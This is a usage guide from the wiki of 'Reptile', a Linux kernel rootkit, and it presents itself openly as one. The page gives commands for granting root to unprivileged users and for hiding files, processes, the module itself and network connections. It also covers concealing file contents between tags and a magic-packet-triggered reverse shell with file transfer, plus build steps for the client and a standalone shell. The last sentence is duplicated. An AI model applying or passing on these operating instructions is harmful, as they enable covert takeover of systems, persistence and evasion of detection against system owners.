Welcome to the Reptile wiki! Here you can see the Reptile's feature usage.

## Give root to unprivileged users

To get root privileges just type: `/reptile/reptile_cmd root`

## Hide files, directories and kernel module

All files and folders that has `reptile` in the name will be hidden. You can configure this in installation script. The following commands hide/unhide files, folders, processes and kernel module.

To hide: `/reptile/reptile_cmd hide`
<br>To unhide: `/reptile/reptile_cmd show`

## Hide processes

To hide processes: `/reptile/reptile_cmd hide <pid>`
<br>To unhide processes: `/reptile/reptile_cmd show <pid>`

## Hide TCP connections

Hide: `/reptile/reptile_cmd tcp <IP> <port> hide`
<br>Unhide: `/reptile/reptile_cmd tcp <IP> <port> show`

## Hide UDP connections

Hide: `/reptile/reptile_cmd udp <IP> <port> hide`
<br>Unhide: `/reptile/reptile_cmd udp <IP> <port> show`

**Note: By default, TCP and UDP hiding feature are hiding all connections to an IP and 
disregarding PORT. If you really want to hide specific connections considering PORT, go to the code and uncomment it on a if statement.**

## File content tampering

All content between tags will be hidden:
```
#<reptile> 
content to hide 
#</reptile>
```
You can configure these tags in installation script.

## Backdoor

The backdoor is a reverse shell triggered by a magic packet sent via TCP, UDP or ICMP protocol.

## Client

Compiling:
```
./setup client
```
The client is MSF-like and its usage is very easy. Run `./client` and just type `help` to see the commands.

<br>
<p align="center">
   <img src="https://imgur.com/1BW2v8a.png">
</p> 
<br>

There are another two binaries: `listener` and `packet`. The `client` binary will handle `listener` and `packet` but you can use them separately if you want:

<br>
<p align="center">
   <img src="https://imgur.com/MTKBqrm.png" width="580" height="410">
</p>
<br>

## Shell

The shell easy to use, just type `help` to see the commands. 

- It already hide its process and connection. 
- Its connection is encrypted
- There is a file uploader and file downloader inside. 
- You can set a delay to receive a reverse connection every time you want. 
- If you run `shell` you will get a full TTY/PTY shell like ssh.

<br>
<p align="center">
   <img src="https://imgur.com/jw568Ad.png">
</p>
<br>

You can compile this shell in a standalone version to use without the Kernel Module:
```
./setup reverse
```
You will need to use `listener` to connect with the standalone reverse shell, because you won't send magic packets. Just compile with: `./setup client` and use `listener` binary!setup client` and use `listener` binary!